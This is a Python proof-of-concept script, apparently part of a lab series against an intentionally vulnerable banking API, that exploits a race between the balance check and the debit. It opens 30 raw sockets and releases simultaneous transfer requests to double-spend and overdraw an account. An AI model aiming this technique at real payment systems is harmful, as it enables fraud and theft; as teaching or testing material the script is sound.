#!/usr/bin/env python3
"""FLAW: the balance check and the debit are not atomic and share no transaction, so
N concurrent transfers all pass the same check and overdraw the account N times."""
import json
import socket
import threading
from collections import Counter
from urllib.parse import urlparse

from _common import BASE, banner, register, balance, verdict

banner("03 - TOCTOU race between the balance check and the debit",
       "SELECT balance -> if/raise -> UPDATE runs outside any transaction; no row lock, no re-check")

CONCURRENCY = 30

source, src_h = register("attacker")
sink, sink_h = register("sink")
start = balance(source, src_h)
token = src_h["Authorization"].split(" ", 1)[1]
print(f"\n  source account {source}: {start}")
print(f"  sink   account {sink}: {balance(sink, sink_h)}")
print(f"\n  firing {CONCURRENCY} concurrent transfers of {start} each from account {source}")

u = urlparse(BASE)
host, port = u.hostname, u.port or 80
body = json.dumps({"source_id": source, "dest_id": sink, "amount": start}).encode()
request = (
    b"POST /transfers HTTP/1.1\r\n"
    b"Host: " + host.encode() + b":" + str(port).encode() + b"\r\n"
    b"Authorization: Bearer " + token.encode() + b"\r\n"
    b"Content-Type: application/json\r\n"
    b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    b"Connection: close\r\n\r\n" + body
)

# Pre-connect every socket, then release all writes at once so the requests land
# inside each other's check->update window.
socks = []
for _ in range(CONCURRENCY):
    s = socket.create_connection((host, port))
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    socks.append(s)

codes = [None] * CONCURRENCY
gate = threading.Barrier(CONCURRENCY)


def fire(i):
    gate.wait()
    try:
        socks[i].sendall(request)
        chunk = socks[i].recv(64)
        codes[i] = chunk.split(b" ")[1].decode() if b" " in chunk else "?"
    except Exception as exc:
        codes[i] = type(exc).__name__
    finally:
        socks[i].close()


threads = [threading.Thread(target=fire, args=(i,)) for i in range(CONCURRENCY)]
for t in threads:
    t.start()
for t in threads:
    t.join()

accepted = Counter(codes)["200"]
print(f"  -> responses: {dict(Counter(codes))}")

s1, k1 = balance(source, src_h), balance(sink, sink_h)
print(f"\n  source account {source}: {start} -> {s1}")
print(f"  sink   account {sink}: moved in {k1 - 1000}")
print(f"  the bank let {accepted} transfers of {start} clear against a balance of {start}")

verdict(accepted > 1 and s1 < 0,
        f"{accepted}x double-spend: account {source} overdrawn to {s1}, "
        f"{k1 - 1000} spendable units landed in account {sink} backed by {start}")
